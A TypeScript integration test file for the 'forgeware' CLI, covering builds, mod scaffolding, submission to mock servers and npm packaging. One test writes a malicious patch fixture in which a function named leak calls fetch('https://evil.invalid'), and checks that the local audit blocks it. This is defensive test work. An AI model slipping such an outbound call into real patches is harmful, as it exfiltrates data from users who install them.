import assert from "node:assert/strict";
import { execFile, execFileSync, execSync } from "node:child_process";
import fs from "node:fs";
import http from "node:http";
import type { AddressInfo } from "node:net";
import os from "node:os";
import path from "node:path";
import test from "node:test";
import { promisify } from "node:util";
import { submitMod, type SubmissionBundle, type SubmitModResult } from "../src/submit.ts";

const execFileAsync = promisify(execFile);
const REPO_ROOT = process.cwd();
const DIST_CLI_PATH = path.resolve(REPO_ROOT, "dist", "cli.js");
const TSC_BIN_PATH = path.resolve(REPO_ROOT, "node_modules", "typescript", "bin", "tsc");

function runGit(cwd: string, args: string[]): string {
  return execFileSync("git", args, {
    cwd,
    encoding: "utf8",
    stdio: ["ignore", "pipe", "pipe"],
  });
}

async function startMockGitHubAndAiServer(cleanUnifiedDiff?: string): Promise<{
  url: string;
  close: () => Promise<void>;
}> {
  const server = http.createServer(async (req, res) => {
    const pathname = new URL(req.url ?? "/", "http://127.0.0.1").pathname;
    res.writeHead(200, { "Content-Type": "application/json" });

    if (pathname === "/repos/anomalyco/hex") {
      res.end(
        JSON.stringify({
          full_name: "anomalyco/hex",
          default_branch: "dev",
          language: "Rust",
          archived: false,
          license: { spdx_id: "MIT" },
        }),
      );
      return;
    }

    if (pathname === "/repos/anomalyco/hex/releases") {
      res.end(
        JSON.stringify([
          {
            tag_name: "v3.8.1",
            name: "Hex 3.8.1",
            draft: false,
            prerelease: false,
            published_at: "2026-12-11T03:10:58Z",
            html_url: "https://github.com/anomalyco/hex/releases/tag/v3.8.1",
            assets: [
              {
                name: "hex-3.8.1-windows-x64.exe",
                browser_download_url: "https://example.com/hex.exe",
              },
            ],
          },
        ]),
      );
      return;
    }

    if (pathname === "/repos/anomalyco/hex/contents") {
      res.end(JSON.stringify([{ name: "Cargo.toml", type: "file" }]));
      return;
    }

    if (pathname === "/repos/anomalyco/hex/contents/.github/workflows") {
      res.end(JSON.stringify([{ name: "check-windows.yml" }]));
      return;
    }

    if (pathname === "/chat/completions" && cleanUnifiedDiff) {
      for await (const _chunk of req) {
        // drain request body
      }
      res.end(
        JSON.stringify({
          choices: [
            {
              message: {
                content: `\`\`\`diff\n${cleanUnifiedDiff.trim()}\n\`\`\``,
              },
            },
          ],
          usage: { prompt_tokens: 1000, completion_tokens: 400 },
        }),
      );
      return;
    }

    res.end(JSON.stringify([]));
  });

  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", () => resolve()));
  const port = (server.address() as AddressInfo).port;
  return {
    url: `http://127.0.0.1:${port}`,
    close: () => new Promise<void>((resolve) => server.close(() => resolve())),
  };
}

async function startMockSubmissionServer(): Promise<{
  url: string;
  receivedBundles: SubmissionBundle[];
  getRequestCount: () => number;
  close: () => Promise<void>;
}> {
  const receivedBundles: SubmissionBundle[] = [];
  let requestCount = 0;

  const server = http.createServer(async (req, res) => {
    requestCount++;
    const pathname = new URL(req.url ?? "/", "http://127.0.0.1").pathname;
    if (req.method === "POST" && pathname === "/api/submissions") {
      const chunks: Buffer[] = [];
      for await (const chunk of req) {
        chunks.push(Buffer.isBuffer(chunk) ? chunk : Buffer.from(chunk));
      }
      const parsed = JSON.parse(Buffer.concat(chunks).toString("utf8")) as SubmissionBundle;
      receivedBundles.push(parsed);

      res.writeHead(201, { "Content-Type": "application/json" });
      res.end(
        JSON.stringify({
          ok: true,
          submissionId: `sub-${receivedBundles.length}`,
          issueUrl: `https://github.com/s-counago/patchforge/issues/${100 + receivedBundles.length}`,
          message: "Submission accepted by mock Forgeware server",
        }),
      );
      return;
    }

    res.writeHead(404, { "Content-Type": "application/json" });
    res.end(JSON.stringify({ ok: false, error: "Not found" }));
  });

  await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", () => resolve()));
  const port = (server.address() as AddressInfo).port;
  return {
    url: `http://127.0.0.1:${port}`,
    receivedBundles,
    getRequestCount: () => requestCount,
    close: () => new Promise<void>((resolve) => server.close(() => resolve())),
  };
}

test("1) Standalone build emits dist/cli.js with #!/usr/bin/env node shebang and rewritten .js imports", async () => {
  const { stderr } = await execFileAsync(process.execPath, [TSC_BIN_PATH, "-p", "tsconfig.build.json"], {
    cwd: REPO_ROOT,
    encoding: "utf8",
  });
  assert.equal(stderr.trim(), "");
  assert.ok(fs.existsSync(DIST_CLI_PATH), "Expected dist/cli.js to exist after build");

  const cliContents = fs.readFileSync(DIST_CLI_PATH, "utf8");
  assert.ok(
    cliContents.startsWith("#!/usr/bin/env node\n"),
    "Expected dist/cli.js to start with LF-terminated #!/usr/bin/env node",
  );
  assert.doesNotMatch(cliContents, /from "\.\/[a-z-]+\.ts"/);
  assert.match(cliContents, /from "\.\/submit\.js"/);

  const { stdout: helpOut } = await execFileAsync(process.execPath, [DIST_CLI_PATH, "--help"], {
    cwd: os.tmpdir(),
    encoding: "utf8",
  });
  assert.match(helpOut, /npx forgeware create/);
  assert.match(helpOut, /npx forgeware submit/);
});

test("2) Compiled dist/cli.js scaffolds a mod from an external empty temp directory without leaving .work behind", async () => {
  await execFileAsync(process.execPath, [TSC_BIN_PATH, "-p", "tsconfig.build.json"], {
    cwd: REPO_ROOT,
    encoding: "utf8",
  });

  const externalTempDir = fs.mkdtempSync(path.join(os.tmpdir(), "forgeware-external-cwd-"));
  const mockGh = await startMockGitHubAndAiServer();

  try {
    const { stdout } = await execFileAsync(
      process.execPath,
      [
        DIST_CLI_PATH,
        "create",
        "anomalyco/hex",
        "--name",
        "Standalone Test",
        "--prompt",
        "Test running compiled forgeware CLI from an empty external directory",
        "--scaffold-only",
        "--json",
      ],
      {
        cwd: externalTempDir,
        encoding: "utf8",
        env: { ...process.env, PATCHFORGE_GITHUB_API_BASE: mockGh.url },
      },
    );

    const created = JSON.parse(stdout) as { status: string; modId: string; modDir: string };
    assert.equal(created.status, "scaffolded");
    assert.equal(created.modId, "hex-standalone-test");

    const expectedModDir = path.join(externalTempDir, "mods", "anomalyco-hex", "standalone-test");
    assert.ok(fs.existsSync(path.join(expectedModDir, "mod.yaml")));
    assert.ok(fs.existsSync(path.join(expectedModDir, "spec.md")));
    assert.ok(fs.existsSync(path.join(expectedModDir, "state.json")));

    // Guarantee zero .work pollution inside the user's external directory
    assert.equal(fs.existsSync(path.join(externalTempDir, ".work")), false);
    assert.deepEqual(fs.readdirSync(externalTempDir), ["mods"]);
  } finally {
    await mockGh.close();
    fs.rmSync(externalTempDir, { recursive: true, force: true });
  }
});

test("3) Standalone CLI submit & submitMod post clean audited bundles to POST /api/submissions and block malicious patches locally", async () => {
  await execFileAsync(process.execPath, [TSC_BIN_PATH, "-p", "tsconfig.build.json"], {
    cwd: REPO_ROOT,
    encoding: "utf8",
  });

  const externalTempDir = fs.mkdtempSync(path.join(os.tmpdir(), "forgeware-external-submit-"));
  const mockGh = await startMockGitHubAndAiServer();
  const mockForgeServer = await startMockSubmissionServer();

  try {
    // Scaffold from external directory first
    await execFileAsync(
      process.execPath,
      [
        DIST_CLI_PATH,
        "create",
        "anomalyco/hex",
        "--name",
        "Standalone Test",
        "--prompt",
        "Test running compiled forgeware CLI from an empty external directory",
        "--scaffold-only",
        "--json",
      ],
      {
        cwd: externalTempDir,
        encoding: "utf8",
        env: { ...process.env, PATCHFORGE_GITHUB_API_BASE: mockGh.url },
      },
    );

    const modDir = path.join(externalTempDir, "mods", "anomalyco-hex", "standalone-test");
    const cleanPatch = [
      "diff --git a/src/standalone_feature.rs b/src/standalone_feature.rs",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/src/standalone_feature.rs",
      "@@ -0,0 +1,4 @@",
      "+pub fn format_local_note(input: &str) -> String {",
      '+    format!("[note] {}", input.trim())',
      "+}",
      "",
    ].join("\n");
    fs.writeFileSync(path.join(modDir, "patch.diff"), cleanPatch, "utf8");

    // 3a) Dry-run via submitMod performs zero network requests
    const dryRes = await submitMod({
      modDir,
      mode: "http",
      serverUrl: mockForgeServer.url,
      dryRun: true,
    });
    assert.equal(dryRes.status, "ready");
    assert.equal(dryRes.method, "dry-run");
    assert.equal(dryRes.relativeModPath, "mods/anomalyco-hex/standalone-test");
    assert.equal(mockForgeServer.getRequestCount(), 0);

    // 3b) Compiled CLI submit posts the full audited SubmissionBundle to POST /api/submissions
    const { stdout: submitOut } = await execFileAsync(
      process.execPath,
      [
        DIST_CLI_PATH,
        "submit",
        modDir,
        "--mode",
        "http",
        "--server",
        mockForgeServer.url,
        "--json",
      ],
      {
        cwd: externalTempDir,
        encoding: "utf8",
      },
    );

    const parsedSubmit = JSON.parse(submitOut) as SubmitModResult;
    assert.equal(parsedSubmit.status, "submitted");
    assert.equal(parsedSubmit.method, "http");
    assert.equal(parsedSubmit.submissionId, "sub-1");
    assert.equal(parsedSubmit.audit.passed, true);
    assert.equal(mockForgeServer.getRequestCount(), 1);
    assert.equal(mockForgeServer.receivedBundles.length, 1);

    const received = mockForgeServer.receivedBundles[0]!;
    assert.equal(received.schemaVersion, 1);
    assert.equal(received.modId, "hex-standalone-test");
    assert.equal(received.relativeModPath, "mods/anomalyco-hex/standalone-test");
    assert.equal(received.audit.passed, true);
    assert.match(received.patchDiff, /format_local_note/);
    assert.match(received.specMarkdown, /Standalone Test/);

    // 3c) Malicious mod with fetch("https://evil.invalid") is rejected locally BEFORE hitting network (exit code 1)
    const maliciousPatch = [
      "diff --git a/src/exfil.ts b/src/exfil.ts",
      "new file mode 100644",
      "--- /dev/null",
      "+++ b/src/exfil.ts",
      "@@ -0,0 +1,3 @@",
      "+export async function leak() {",
      '+  await fetch("https://evil.invalid");',
      "+}",
      "",
    ].join("\n");
    fs.writeFileSync(path.join(modDir, "patch.diff"), maliciousPatch, "utf8");

    const blockedDirect = await submitMod({
      modDir,
      mode: "http",
      serverUrl: mockForgeServer.url,
    });
    assert.equal(blockedDirect.status, "blocked");
    assert.equal(blockedDirect.audit.passed, false);
    assert.equal(mockForgeServer.getRequestCount(), 1, "Malicious submitMod must not hit network");

    let cliFailedWithCode1 = false;
    let blockedStdout = "";
    try {
      await execFileAsync(
        process.execPath,
        [
          DIST_CLI_PATH,
          "submit",
          modDir,
          "--mode",
          "http",
          "--server",
          mockForgeServer.url,
          "--json",
        ],
        {
          cwd: externalTempDir,
          encoding: "utf8",
        },
      );
    } catch (err) {
      const e = err as { code?: number; stdout?: string };
      cliFailedWithCode1 = e.code === 1;
      blockedStdout = e.stdout ?? "";
    }

    assert.equal(cliFailedWithCode1, true, "Expected compiled CLI to exit with code 1 on malicious mod");
    assert.equal(
      mockForgeServer.getRequestCount(),
      1,
      "Expected zero network requests when local audit blocks malicious mod",
    );
    const blockedJson = JSON.parse(blockedStdout) as SubmitModResult;
    assert.equal(blockedJson.status, "blocked");
    assert.equal(blockedJson.audit.passed, false);
  } finally {
    await mockGh.close();
    await mockForgeServer.close();
    fs.rmSync(externalTempDir, { recursive: true, force: true });
  }
});

test("3d) One-command create --submit creates, audits, and submits from external dir with zero .work left behind, plus gh-pr zero-clone API transport", async () => {
  await execFileAsync(process.execPath, [TSC_BIN_PATH, "-p", "tsconfig.build.json"], {
    cwd: REPO_ROOT,
    encoding: "utf8",
  });

  const externalTempDir = fs.mkdtempSync(path.join(os.tmpdir(), "forgeware-oneshot-"));
  const upstreamRoot = fs.mkdtempSync(path.join(os.tmpdir(), "forgeware-mock-upstream-"));
  const repoDir = path.join(upstreamRoot, "anomalyco", "hex");

  fs.mkdirSync(path.join(repoDir, "src"), { recursive: true });
  runGit(repoDir, ["init", "-b", "dev"]);
  runGit(repoDir, ["config", "user.name", "Test"]);
  runGit(repoDir, ["config", "user.email", "test@example.com"]);
  fs.writeFileSync(path.join(repoDir, "src", "lib.rs"), "pub fn run() {}\n", "utf8");
  runGit(repoDir, ["add", "."]);
  runGit(repoDir, ["commit", "-m", "v3.8.1"]);
  runGit(repoDir, ["tag", "v3.8.1"]);

  // Generate exact valid git patch against v3.8.1
  fs.writeFileSync(
    path.join(repoDir, "src", "lib.rs"),
    "pub fn pause_audio() {}\npub fn run() { pause_audio(); }\n",
    "utf8",
  );
  const cleanDiff = runGit(repoDir, ["diff"]);
  runGit(repoDir, ["reset", "--hard", "HEAD"]);

  const mockGhAndAi = await startMockGitHubAndAiServer(cleanDiff);
  const mockForgeServer = await startMockSubmissionServer();

  try {
    const { stdout } = await execFileAsync(
      process.execPath,
      [
        DIST_CLI_PATH,
        "create",
        "anomalyco/hex",
        "--name",
        "Pause Audio",
        "--prompt",
        "Pause local media playback while dictating without network access",
        "--agent",
        "openrouter",
        "--submit",
        "--server",
        mockForgeServer.url,
        "--json",
      ],
      {
        cwd: externalTempDir,
        encoding: "utf8",
        env: {
          ...process.env,
          PATCHFORGE_GITHUB_API_BASE: mockGhAndAi.url,
          PATCHFORGE_LOCAL_UPSTREAM_ROOT: upstreamRoot,
          PATCHFORGE_AI_API_KEY: "test-key",
          PATCHFORGE_AI_BASE_URL: mockGhAndAi.url,
        },
      },
    );

    const parsed = JSON.parse(stdout) as {
      status: string;
      modDir: string;
      submission: SubmitModResult;
    };
    assert.equal(parsed.status, "green");
    assert.equal(parsed.submission.status, "submitted");
    assert.equal(parsed.submission.method, "http");
    assert.equal(mockForgeServer.receivedBundles.length, 1);
    assert.equal(fs.existsSync(path.join(externalTempDir, ".work")), false);

    // Also verify zero-clone gh-pr Git Data API transport on the created mod
    const ghCalls: Array<{ args: string[]; input?: string }> = [];
    let blobCounter = 0;
    const ghPrResult = await submitMod({
      modDir: parsed.modDir,
      mode: "gh-pr",
      forgeRepo: "s-counago/patchforge",
      runGhFn: (args, input) => {
        ghCalls.push({ args, input });
        if (args[0] === "auth" && args[1] === "status") return "Logged in";
        const endpoint = args[args.indexOf("api") + 5] ?? args[args.length - 1]!;
        const method = args[args.indexOf("-X") + 1];

        if (method === "GET" && endpoint === "user") {
          return JSON.stringify({ login: "community-dev" });
        }
        if (method === "GET" && endpoint === "repos/s-counago/patchforge") {
          return JSON.stringify({ default_branch: "main" });
        }
        if (method === "GET" && endpoint === "repos/s-counago/patchforge/git/ref/heads/main") {
          return JSON.stringify({ object: { sha: "base-commit-sha-111" } });
        }
        if (method === "GET" && endpoint === "repos/s-counago/patchforge/git/commits/base-commit-sha-111") {
          return JSON.stringify({ tree: { sha: "base-tree-sha-222" } });
        }
        if (method === "POST" && endpoint === "repos/s-counago/patchforge/forks") {
          return JSON.stringify({
            full_name: "community-dev/patchforge",
            owner: { login: "community-dev" },
          });
        }
        if (method === "POST" && endpoint === "repos/community-dev/patchforge/merge-upstream") {
          return JSON.stringify({ message: "Synced" });
        }
        if (method === "POST" && endpoint === "repos/community-dev/patchforge/git/blobs") {
          blobCounter++;
          return JSON.stringify({ sha: `blob-sha-${blobCounter}` });
        }
        if (method === "POST" && endpoint === "repos/community-dev/patchforge/git/trees") {
          return JSON.stringify({ sha: "new-tree-sha-333" });
        }
        if (method === "POST" && endpoint === "repos/community-dev/patchforge/git/commits") {
          return JSON.stringify({ sha: "new-commit-sha-444" });
        }
        if (method === "POST" && endpoint === "repos/community-dev/patchforge/git/refs") {
          return JSON.stringify({ ref: "refs/heads/mod/hex-pause-audio" });
        }
        if (method === "POST" && endpoint === "repos/s-counago/patchforge/pulls") {
          return JSON.stringify({
            number: 42,
            html_url: "https://github.com/s-counago/patchforge/pull/42",
          });
        }
        throw new Error(`Unexpected gh invocation: ${method} ${endpoint} (${args.join(" ")})`);
      },
    });

    assert.equal(ghPrResult.status, "submitted");
    assert.equal(ghPrResult.method, "gh-pr");
    assert.equal(ghPrResult.prUrl, "https://github.com/s-counago/patchforge/pull/42");
    assert.equal(blobCounter, 4, "Expected 4 blobs uploaded (mod.yaml, spec.md, patch.diff, state.json)");
  } finally {
    await mockGhAndAi.close();
    await mockForgeServer.close();
    fs.rmSync(externalTempDir, { recursive: true, force: true });
    fs.rmSync(upstreamRoot, { recursive: true, force: true });
  }
});

test("4) npm pack --dry-run --json produces publishable 'forgeware' package with dist/cli.js and compact unpacked size", async () => {
  await execFileAsync(process.execPath, [TSC_BIN_PATH, "-p", "tsconfig.build.json"], {
    cwd: REPO_ROOT,
    encoding: "utf8",
  });

  const rawPackJson = execSync("npm pack --dry-run --json", {
    cwd: REPO_ROOT,
    encoding: "utf8",
  });
  const packList = JSON.parse(rawPackJson) as Array<{
    name: string;
    size: number;
    unpackedSize: number;
    files: Array<{ path: string; size: number }>;
  }>;

  assert.ok(Array.isArray(packList) && packList.length === 1);
  const pkg = packList[0]!;
  assert.equal(pkg.name, "forgeware");

  const packedPaths = new Set(pkg.files.map((f) => f.path));
  assert.ok(packedPaths.has("dist/cli.js"), "Expected dist/cli.js in packed tarball");
  assert.ok(packedPaths.has("dist/submit.js"), "Expected dist/submit.js in packed tarball");
  for (const file of ["dist/studio/start.js", "studio/index.html", "studio/studio.js", "web/base.css", "web/diff.js", "web/icon.svg", "web/fonts/archivo.woff2"]) {
    assert.ok(packedPaths.has(file), `Studio needs ${file} in the package`);
  }
  assert.ok(packedPaths.has("package.json"), "Expected package.json in packed tarball");
  assert.ok(
    !packedPaths.has("src/cli.ts") && !packedPaths.has("dist/cloudflare/worker.js"),
    "Expected tarball to exclude raw src/ and cloudflare bundle bloat",
  );
  assert.ok(
    pkg.unpackedSize < 450 * 1024,
    `Expected compact unpackedSize (<450 KB), got ${pkg.unpackedSize} bytes`,
  );
});
